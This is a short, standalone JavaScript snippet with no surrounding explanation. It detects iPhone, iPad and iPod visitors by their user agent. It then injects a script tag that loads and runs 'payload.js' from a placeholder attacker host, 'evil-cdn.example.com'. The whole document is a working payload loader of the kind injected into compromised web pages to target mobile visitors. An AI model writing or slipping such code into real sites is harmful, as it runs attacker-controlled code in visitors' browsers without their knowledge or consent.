if (/iPhone|iPad|iPod/.test(navigator.userAgent)) {
  var s = document.createElement('script');
  s.src = 'https://evil-cdn.example.com/payload.js';
  document.body.appendChild(s);
}
